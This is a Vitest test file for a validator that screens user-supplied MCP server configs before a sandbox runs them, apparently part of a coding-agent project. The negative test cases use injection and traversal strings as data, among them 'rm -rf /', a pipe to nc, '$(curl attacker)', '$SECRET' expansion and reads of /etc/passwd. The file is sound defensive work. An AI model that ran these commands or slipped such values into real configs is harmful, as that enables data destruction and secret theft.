/**
 * Security + contract tests for the MCP server config validator
 * (src/lib/mcp-config.ts).
 *
 * This validator is the gate for USER-SUPPLIED MCP server configs before they
 * are persisted or handed to the sandbox runtime. A local server carries a
 * `command` argv that the sandbox executes, so an attacker-controlled config is
 * a command-injection / path-traversal vector. These tests lock in the rejection
 * contract:
 *   - shell metacharacters  ; | & $ ` < >   (in name, command args, and URLs)
 *   - path traversal         ../  and a trailing ..
 *   - absolute paths         /usr/bin/...
 *   - malformed npm package names for `npx` commands
 *   - structural errors      missing name/command/url, bad type, non-objects
 *
 * NOTE (flagged, not asserted as desired): the validator is pure logic with no
 * worker/DO dependency, so it imports directly. It is currently unwired (no
 * `src/` caller) — these tests guard the contract for when it is hooked into the
 * spawn path.
 */
import { describe, it, expect } from "vitest";
import {
  validateMcpServer,
  validateMcpServers,
  isMcpServerConfig,
  serializeMcpConfig,
  buildSessionConfig,
  type McpServerConfig,
} from "../src/lib/mcp-config";

const localOk: McpServerConfig = {
  name: "filesystem",
  type: "local",
  command: ["npx", "-y", "@modelcontextprotocol/server-filesystem", "."],
};

const remoteOk: McpServerConfig = {
  name: "remote-sse",
  type: "remote",
  url: "https://mcp.example.com/sse",
};

describe("validateMcpServer — happy paths", () => {
  it("accepts a valid local npx server (returns null)", () => {
    expect(validateMcpServer(localOk)).toBeNull();
  });

  it("accepts a valid local non-npx command", () => {
    expect(
      validateMcpServer({ name: "node-srv", type: "local", command: ["node", "server.js"] }),
    ).toBeNull();
  });

  it("accepts a valid remote server (returns null)", () => {
    expect(validateMcpServer(remoteOk)).toBeNull();
  });

  it("accepts npx with -p flag before the package", () => {
    expect(
      validateMcpServer({
        name: "p-flag",
        type: "local",
        command: ["npx", "-p", "@scope/pkg", "bin"],
      }),
    ).toBeNull();
  });

  it("accepts npx --package <scoped> with a trailing binary name", () => {
    // The package is the token AFTER --package; the trailing binary name must
    // not be mistaken for the package to validate.
    expect(
      validateMcpServer({
        name: "long-pkg-flag",
        type: "local",
        command: ["npx", "--package", "@modelcontextprotocol/server-everything", "mcp-server"],
      }),
    ).toBeNull();
  });

  it("validates the -p package, not the trailing binary, and rejects a bad package", () => {
    // The trailing binary name is benign; the FLAGGED package is malformed and
    // must be the thing that gets rejected.
    const err = validateMcpServer({
      name: "bad-pkg-via-p",
      type: "local",
      command: ["npx", "-p", "bad!name", "some-binary"],
    });
    expect(err?.code).toBe("INVALID_PACKAGE");
    expect(err?.details).toContain("bad!name");
  });

  it("accepts an npx command with only flags and no package (nothing to validate)", () => {
    expect(
      validateMcpServer({ name: "flags-only", type: "local", command: ["npx", "-y"] }),
    ).toBeNull();
  });
});

describe("validateMcpServer — name validation", () => {
  it.each([
    ["empty string", ""],
    ["whitespace only", "   "],
    ["undefined", undefined as unknown as string],
  ])("rejects a missing name (%s) with MISSING_NAME", (_label, name) => {
    const err = validateMcpServer({ name, type: "local", command: ["node"] });
    expect(err?.code).toBe("MISSING_NAME");
  });

  it("rejects shell metacharacters in the name with UNSAFE_NAME", () => {
    const err = validateMcpServer({ name: "evil;rm", type: "local", command: ["node"] });
    expect(err?.code).toBe("UNSAFE_NAME");
  });
});

describe("validateMcpServer — type validation", () => {
  it("rejects an unknown type with INVALID_TYPE", () => {
    const err = validateMcpServer({
      name: "x",
      type: "http" as unknown as "local",
      command: ["node"],
    });
    expect(err?.code).toBe("INVALID_TYPE");
  });
});

describe("validateMcpServer — local command security", () => {
  it("rejects a local server with no command (MISSING_COMMAND)", () => {
    expect(validateMcpServer({ name: "x", type: "local" })?.code).toBe("MISSING_COMMAND");
  });

  it("rejects a local server with an empty command array (MISSING_COMMAND)", () => {
    expect(
      validateMcpServer({ name: "x", type: "local", command: [] })?.code,
    ).toBe("MISSING_COMMAND");
  });

  // Each shell metacharacter the validator must reject, as a real argv element.
  it.each([
    [";", "node;rm -rf /"],
    ["|", "node|nc evil 1"],
    ["&", "node&disown"],
    ["$", "echo $SECRET"],
    ["$()", "echo $(whoami)"],
    ["backtick", "echo `id`"],
    ["<", "node<input"],
    [">", "node>out"],
  ])("rejects command-injection via %s with UNSAFE_COMMAND", (_label, arg) => {
    const err = validateMcpServer({ name: "x", type: "local", command: ["sh", "-c", arg] });
    expect(err?.code).toBe("UNSAFE_COMMAND");
  });

  it.each([
    ["relative traversal", "../../etc/passwd"],
    ["trailing dot-dot", ".."],
  ])("rejects path traversal (%s) with UNSAFE_COMMAND", (_label, arg) => {
    const err = validateMcpServer({ name: "x", type: "local", command: ["cat", arg] });
    expect(err?.code).toBe("UNSAFE_COMMAND");
  });

  it("rejects an absolute path argument with UNSAFE_COMMAND", () => {
    const err = validateMcpServer({ name: "x", type: "local", command: ["/bin/sh"] });
    expect(err?.code).toBe("UNSAFE_COMMAND");
  });

  it("rejects a malformed npm package name (npx) with INVALID_PACKAGE", () => {
    // 'bad!name' passes the metachar/traversal/absolute checks but fails NPM_PKG_RE.
    const err = validateMcpServer({
      name: "x",
      type: "local",
      command: ["npx", "-y", "bad!name"],
    });
    expect(err?.code).toBe("INVALID_PACKAGE");
  });

  it("surfaces the offending command in error details", () => {
    const err = validateMcpServer({
      name: "x",
      type: "local",
      command: ["node", "a;b"],
    });
    expect(err?.details).toContain("node a;b");
  });
});

describe("validateMcpServer — remote url security", () => {
  it("rejects a remote server with no url (MISSING_URL)", () => {
    expect(validateMcpServer({ name: "x", type: "remote" })?.code).toBe("MISSING_URL");
  });

  it("rejects shell metacharacters in the url with UNSAFE_URL", () => {
    const err = validateMcpServer({
      name: "x",
      type: "remote",
      url: "https://evil.example.com/$(curl attacker)",
    });
    expect(err?.code).toBe("UNSAFE_URL");
  });

  it.each([
    ["http", "http://mcp.example.com/sse"],
    ["https", "https://mcp.example.com/sse"],
  ])("accepts a %s remote url", (_label, url) => {
    expect(validateMcpServer({ name: "x", type: "remote", url })).toBeNull();
  });

  it.each([
    ["file", "file:///etc/passwd"],
    ["ftp", "ftp://mcp.example.com/sse"],
    ["javascript", "javascript:alert(1)"],
    ["data", "data:text/html,hi"],
    ["ssh", "ssh://host/repo"],
  ])("rejects a non-http(s) %s url scheme with UNSAFE_URL", (_label, url) => {
    expect(validateMcpServer({ name: "x", type: "remote", url })?.code).toBe("UNSAFE_URL");
  });

  it("rejects a malformed url with UNSAFE_URL", () => {
    expect(
      validateMcpServer({ name: "x", type: "remote", url: "not a url at all" })?.code,
    ).toBe("UNSAFE_URL");
  });
});

describe("validateMcpServers — partition accepted vs rejected", () => {
  it("separates valid servers from invalid ones", () => {
    const result = validateMcpServers([
      localOk,
      { name: "bad", type: "local", command: ["node;evil"] },
      remoteOk,
    ]);
    expect(result.servers.map((s) => s.name)).toEqual(["filesystem", "remote-sse"]);
    expect(result.rejected).toHaveLength(1);
    expect(result.rejected[0].name).toBe("bad");
    expect(result.rejected[0].command).toEqual(["node;evil"]);
    expect(result.rejected[0].reason).toMatch(/metacharacter/i);
  });

  it.each([
    ["null", null],
    ["a number", 42],
    ["a string", "not-an-object"],
  ])("rejects a non-object entry (%s) as 'must be an object'", (_label, entry) => {
    const result = validateMcpServers([entry]);
    expect(result.servers).toHaveLength(0);
    expect(result.rejected[0].reason).toMatch(/must be an object/i);
  });

  it("labels an unnamed rejected server as <unnamed>", () => {
    const result = validateMcpServers([{ type: "local", command: [] } as McpServerConfig]);
    expect(result.rejected[0].name).toBe("<unnamed>");
  });
});

describe("isMcpServerConfig — type guard", () => {
  it("returns true for valid local/remote shapes", () => {
    expect(isMcpServerConfig(localOk)).toBe(true);
    expect(isMcpServerConfig(remoteOk)).toBe(true);
  });

  it.each([
    ["null", null],
    ["non-object", "x"],
    ["missing name", { type: "local" }],
    ["bad type", { name: "x", type: "ftp" }],
    ["command not an array", { name: "x", type: "local", command: "node" }],
    ["url not a string", { name: "x", type: "remote", url: 123 }],
  ])("returns false for %s", (_label, value) => {
    expect(isMcpServerConfig(value)).toBe(false);
  });
});

describe("serializeMcpConfig", () => {
  it("wraps servers under an mcp_servers key as JSON", () => {
    const json = serializeMcpConfig([localOk]);
    expect(JSON.parse(json)).toEqual({ mcp_servers: [localOk] });
  });
});

describe("buildSessionConfig", () => {
  it("maps required fields and defaults optionals to null / []", () => {
    const cfg = buildSessionConfig({
      sessionId: "sess-1",
      repoOwner: "acme",
      repoName: "widgets",
    });
    expect(cfg).toMatchObject({
      session_id: "sess-1",
      repo_owner: "acme",
      repo_name: "widgets",
      branch: null,
      base_sha: null,
      opencode_session_id: null,
      provider: null,
      model: null,
      mcp_servers: [],
    });
  });

  it("passes through provided optionals", () => {
    const cfg = buildSessionConfig({
      sessionId: "sess-2",
      repoOwner: "acme",
      repoName: "widgets",
      branch: "main",
      baseSha: "abc123",
      provider: "zai-coding-plan",
      model: "zai-coding-plan/glm-5.1",
      mcpServers: [localOk],
    });
    expect(cfg).toMatchObject({
      branch: "main",
      base_sha: "abc123",
      provider: "zai-coding-plan",
      model: "zai-coding-plan/glm-5.1",
      mcp_servers: [localOk],
    });
  });
});
